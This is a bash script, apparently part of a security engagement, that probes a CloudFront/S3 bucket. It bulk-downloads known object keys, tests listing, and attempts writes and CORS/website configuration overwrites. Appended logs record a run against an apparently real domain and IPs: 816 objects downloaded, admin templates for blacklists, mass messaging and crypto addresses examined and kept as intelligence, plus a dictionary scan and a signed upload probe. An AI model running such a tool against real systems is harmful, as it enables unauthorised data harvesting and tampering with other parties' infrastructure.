#!/usr/bin/env bash
# CloudFront(或 S3 直连) 静态桶：已知键匿名直读批量验证 + 列举/写面阴性对照
#   BUCKET_HOST=sookasenbackkg.example.com KEYS=keys.txt bash cloudfront_s3_anon_getobject.sh
# keys.txt 每行一个对象键（相对路径，中文原样写，脚本内 URL 编码）
set -u
HOST="${BUCKET_HOST:?need BUCKET_HOST}"
KEYS="${KEYS:?need KEYS}"
OUT="${OUT:-out}"; mkdir -p "$OUT"
CURL="curl -sk --noproxy '*' --http1.1 --max-time 30"
BASE="https://${HOST}"

# [0] 定性：CloudFront / S3 / 普通 web
$CURL -D- -o /dev/null "${BASE}/" | sed -n '1p;/^server:/Ip;/^x-cache:/Ip;/^x-amz-bucket-region:/Ip' | tee "$OUT/fingerprint.txt"

# [1] 列举判定：必须看 <ListBucketResult>，只看 200 会被 SPA 回落骗
printf '[list] '
$CURL -o "$OUT/list.txt" -w '%{http_code} ' "${BASE}/?list-type=2&max-keys=5"
grep -q '<ListBucketResult>' "$OUT/list.txt" && echo "匿名可列举(改用 list&download 打法)" || echo "不可列举 → 只能靠已知键"
head -c 300 "$OUT/list.txt"; echo

# [2] 已知键批量直读
: > "$OUT/ok.txt"
while IFS= read -r KEY; do
  [ -z "$KEY" ] && continue
  ENC=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$KEY")
  read -r CODE LEN CT < <($CURL -o "$OUT/obj.bin" -w '%{http_code} %{size_download} %{content_type}' "${BASE}/${ENC}")
  MAGIC=$(head -c 4 "$OUT/obj.bin" | xxd -p)
  echo "$CODE $LEN $CT $MAGIC $KEY"
  [ "$CODE" = "200" ] && cp "$OUT/obj.bin" "$OUT/dl_$(basename "$KEY" | tr -c 'A-Za-z0-9._-' '_')" && echo "$KEY" >> "$OUT/ok.txt"
done < "$KEYS"
echo "[+] 命中 $(wc -l < "$OUT/ok.txt") 个对象，明细见 stdout / $OUT/dl_*"

# [3] 阴性对照：随机键必须 403/404
printf '[neg] random key -> '
$CURL -o "$OUT/neg.txt" -w '%{http_code}\n' "${BASE}/artex_no_such_key_${RANDOM}.bin"
head -c 200 "$OUT/neg.txt"; echo

# [4] 写面（CloudFront 前置时一般是 CDN 拒绝，报文为 HTML）
printf '[put new]  '; $CURL -o "$OUT/put.txt" -w '%{http_code}\n' -X PUT --data 'hello' "${BASE}/artex_probe_${RANDOM}.txt"
printf '[put ?uploads] '; $CURL -o /dev/null -w '%{http_code}\n' -X POST "${BASE}/?uploads"
printf '[put ?cors] '; $CURL -o /dev/null -w '%{http_code}\n' -X PUT --data '<CORSConfiguration/>' "${BASE}/?cors"
printf '[put ?website] '; $CURL -o /dev/null -w '%{http_code}\n' -X PUT --data '<WebsiteConfiguration/>' "${BASE}/?website"
head -c 300 "$OUT/put.txt"; echo

# [5] 写探针回读（确认未落盘）
printf '[readback after put] '
$CURL -o /dev/null -w '%{http_code}\n' "${BASE}/artex_probe_ttl.txt"

# [6] 多 IP 一致性（A 记录逐个 --resolve）
for IP in ${IPS:-}; do
  printf '[ip %s] ' "$IP"
  $CURL --resolve "${HOST}:443:${IP}" -o /dev/null -w '%{http_code}\n' "$BASE/$(head -1 "$KEYS" | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read().strip()))')"
done

# ---------- 本次实测回显（2026-11-04，task#10 / finding#148 + finding#149 利用上限）----------
# [0] server: CloudFront
# [1] GET /?list-type=2 -> HTTP/2 403
#     <?xml version="1.0"?><Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>
# [2] GET /blacklist/IP%E5%9C%B0%E5%9D%80%E6%89%B9%E9%87%8F%E5%AF%BC%E5%85%A5%E6%A8%A1%E6%9D%BF.xlsx
#     -> HTTP/2 200  content-type: binary/octet-stream  content-length: 10268
#        x-amz-server-side-encryption: AES256   magic=504b0304 (PK.., 真实 xlsx)
#     共 307 个键全部 200：blacklist/、siteInnerMsg/(9 个后台导入模板 xlsx)、
#     pay/banklogo/、paytype/(支付通道图标)、usdtmerchant_bank/(收款码类图标)
#     对 213.176.104.88 / 34.74 / 55.230 --resolve 三 IP 结果一致
# [3] 随机键 -> 403 AccessDenied
# [4] PUT /zzq-test.txt -> HTTP/2 403
#     <HTML><TITLE>ERROR: The request could not be satisfied</TITLE>...
#     This distribution is not configured to allow the HTTP method
#     （注意：这是 CloudFront 分发行为，不是 S3 桶 ACL，结论措辞别写错）
#
# ---- finding#149 新增（利用上限轮，2026-11-04 09:08-09:16 UTC）----
# [2] 全量：816 个对象键 100% HTTP 200，总计 29,908,863 字节（~29.9MB），四 IP 一致
#     9 个后台导入模板 xlsx 已 unzip 确认结构：blacklist(IP/手机/设备/邮箱/银行卡/批量匹配)、
#     siteInnerMsg(指定会员群发，单次 ≤10000 账号)、虚拟币地址、域名配置
# [3] GET /?list-type=2 / ?acl / ?policy -> 403 AccessDenied；?cors / ?versioning 同样 403
# [4] PUT /artex-probe-ttl.txt -> 403 "not configured to allow the HTTP request method"；
#     POST /?uploads、OPTIONS 亦 403
# [5] 回读 PUT 过的键 -> 403，确认未落盘
# [6] 2550 条目录/配置/备份/APK 字典扫描：仅 index.html(8B) 与 test.txt(11B "success123") 200
# [7] 应用侧上传面（业务域 www.anbo1760.com）：POST /api\component\memberfile\upload
#     X-KK-SIGN: <offline sha1 sign>, body {} ->
#     {"code":10901,"data":null,"msg":"Background management login information is invalid"}
#     → 上传面全部在后台登录墙之后
# 结论：无写、无列、无配置/备份泄露、无匿名上传，不产生服务器权限或会话；模板字段留作情报